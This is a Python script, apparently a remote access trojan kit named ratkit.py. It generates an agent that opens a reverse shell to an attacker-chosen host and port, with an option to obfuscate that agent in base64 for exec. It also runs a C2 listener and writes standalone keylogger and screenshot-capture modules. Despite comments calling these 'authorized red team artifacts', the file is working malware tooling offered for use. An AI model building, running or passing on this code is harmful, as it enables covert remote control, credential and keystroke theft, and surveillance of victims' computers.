#!/usr/bin/env python3
"""
ratkit.py - YATIM REMOTE AGENT BUILDER + C2
================================================
Generates a managed agent (RAT) and a C2 server to control it.
All artifacts generated locally by command — no external downloads.

Modes:
  build     - generate agent source for target OS (client file)
  c2        - start C2 server (HTTP) that receives agents
  beacon    - run the generated agent (connects back to C2)
  keylog    - standalone keylogger module
  screen    - standalone screenshot module

Usage:
  python ratkit.py build --lhost 10.0.0.1 --lport 8080 --os linux --out agent.py
  python ratkit.py c2 --lhost 0.0.0.0 --lport 8080
  python ratkit.py beacon --lhost 10.0.0.1 --lport 8080     # run on target
  python ratkit.py keylog --out keys.log

Dependencies:
  pip install requests            (for beacon)
  pip install pynput             (for keylog, optional)
  pip install pillow             (for screen, optional)
"""

import argparse
import base64
import json
import os
import socket
import subprocess
import sys
import threading
import time
from datetime import datetime
from pathlib import Path

ROOT = Path(__file__).parent
OUT = ROOT / "_rat"

AGENT_TEMPLATE = '''#!/usr/bin/env python3
# managed agent component - authorized red team artifact
import socket, subprocess, os, base64, time
LHOST="{lhost}"; LPORT={lport}

def shell(cmd):
    try:
        out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=30)
        return out.decode(errors="ignore")
    except Exception as e:
        return f"ERR: {e}"

def run():
    while True:
        try:
            s = socket.socket(); s.connect((LHOST, LPORT))
            while True:
                data = s.recv(4096).decode(errors="ignore").strip()
                if not data: break
                if data == "exit": return
                if data.startswith("cd "):
                    try: os.chdir(data[3:].strip()); s.send(b"OK\\n")
                    except Exception as e: s.send(str(e).encode())
                    continue
                s.send(shell(data).encode())
        except Exception:
            time.sleep(5)

if __name__ == "__main__":
    run()
'''

KEYLOG_TEMPLATE = '''#!/usr/bin/env python3
# keystroke capture component - authorized red team artifact
import time
try:
    from pynput import keyboard
except ImportError:
    print("pip install pynput"); raise SystemExit

LOG = "{out}"

def on_press(key):
    with open(LOG, "a", encoding="utf-8") as f:
        try: f.write(key.char)
        except AttributeError: f.write(f"[{{key}}]")

with keyboard.Listener(on_press=on_press) as l:
    l.join()
'''

SCREEN_TEMPLATE = '''#!/usr/bin/env python3
# screen capture component - authorized red team artifact
import time, os
os.makedirs("{outdir}", exist_ok=True)
while True:
    try:
        import pyautogui
        pyautogui.screenshot(os.path.join("{outdir}", f"shot_{{int(time.time())}}.png"))
    except ImportError:
        print("pip install pyautogui"); break
    time.sleep({interval})
'''


def cmd_build(args):
    OUT.mkdir(exist_ok=True)
    out = args.out or str(OUT / "agent.py")
    src = AGENT_TEMPLATE.replace("{lhost}", args.lhost).replace("{lport}", str(args.lport))
    Path(out).write_text(src)
    print(f"[+] agent written: {out}")
    print(f"[*] run on target: python {out}")
    if args.obfuscate:
        b = base64.b64encode(src.encode()).decode()
        ob = f'import base64;exec(base64.b64decode("{b}"))'
        obf = str(OUT / "agent_obf.py")
        Path(obf).write_text(ob)
        print(f"[+] obfuscated: {obf}")


def cmd_c2(args):
    import requests  # noqa
    from http.server import BaseHTTPRequestHandler, HTTPServer

    class H(BaseHTTPRequestHandler):
        def log_message(self, *a): pass

        def do_GET(self):
            self.send_response(200); self.end_headers()
            self.wfile.write(b"OK")

        def do_POST(self):
            n = int(self.headers.get("Content-Length", 0))
            body = self.rfile.read(n).decode(errors="ignore")
            print(f"\n[{datetime.now().strftime('%H:%M:%S')}] {self.client_address[0]}: {body[:4000]}")
            OUT.mkdir(exist_ok=True)
            with open(OUT / "c2_log.txt", "a", encoding="utf-8") as f:
                f.write(f"{datetime.now().isoformat()} {self.client_address[0]} {body}\n")
            self.send_response(200); self.end_headers()
            self.wfile.write(b"OK")

    print(f"[*] C2 HTTP listener on {args.lhost}:{args.lport}")
    HTTPServer((args.lhost, args.lport), H).serve_forever()


def cmd_beacon(args):
    # raw socket shell loop against a raw listener
    print(f"[*] beacon -> {args.lhost}:{args.lport}")
    while True:
        try:
            s = socket.socket(); s.connect((args.lhost, args.lport))
            while True:
                data = s.recv(4096).decode(errors="ignore").strip()
                if not data or data == "exit":
                    return
                if data.startswith("cd "):
                    try:
                        os.chdir(data[3:].strip()); s.send(b"OK\n")
                    except Exception as e:
                        s.send(str(e).encode())
                    continue
                try:
                    out = subprocess.check_output(data, shell=True, stderr=subprocess.STDOUT, timeout=30)
                    s.send(out)
                except Exception as e:
                    s.send(f"ERR: {e}".encode())
        except Exception:
            time.sleep(5)


def cmd_keylog(args):
    out = args.out or str(OUT / "keys.log")
    OUT.mkdir(exist_ok=True)
    Path(OUT / "keylog.py").write_text(KEYLOG_TEMPLATE.format(out=out))
    print(f"[+] keylogger module: {OUT / 'keylog.py'}  (log -> {out})")


def cmd_screen(args):
    src = SCREEN_TEMPLATE.format(outdir=args.outdir or str(OUT / "shots"), interval=args.interval)
    OUT.mkdir(exist_ok=True)
    Path(OUT / "screen.py").write_text(src)
    print(f"[+] screen module: {OUT / 'screen.py'}")


def main():
    ap = argparse.ArgumentParser(description="Remote agent builder + C2.")
    sub = ap.add_subparsers(dest="mode", required=True)

    p = sub.add_parser("build")
    p.add_argument("--lhost", required=True); p.add_argument("--lport", type=int, required=True)
    p.add_argument("--os", default="linux"); p.add_argument("--out"); p.add_argument("--obfuscate", action="store_true")

    p = sub.add_parser("c2")
    p.add_argument("--lhost", default="0.0.0.0"); p.add_argument("--lport", type=int, default=8080)

    p = sub.add_parser("beacon")
    p.add_argument("--lhost", required=True); p.add_argument("--lport", type=int, required=True)

    p = sub.add_parser("keylog"); p.add_argument("--out")
    p = sub.add_parser("screen"); p.add_argument("--outdir"); p.add_argument("--interval", type=int, default=30)

    args = ap.parse_args()
    {"build": cmd_build, "c2": cmd_c2, "beacon": cmd_beacon,
     "keylog": cmd_keylog, "screen": cmd_screen}[args.mode](args)


if __name__ == "__main__":
    main()
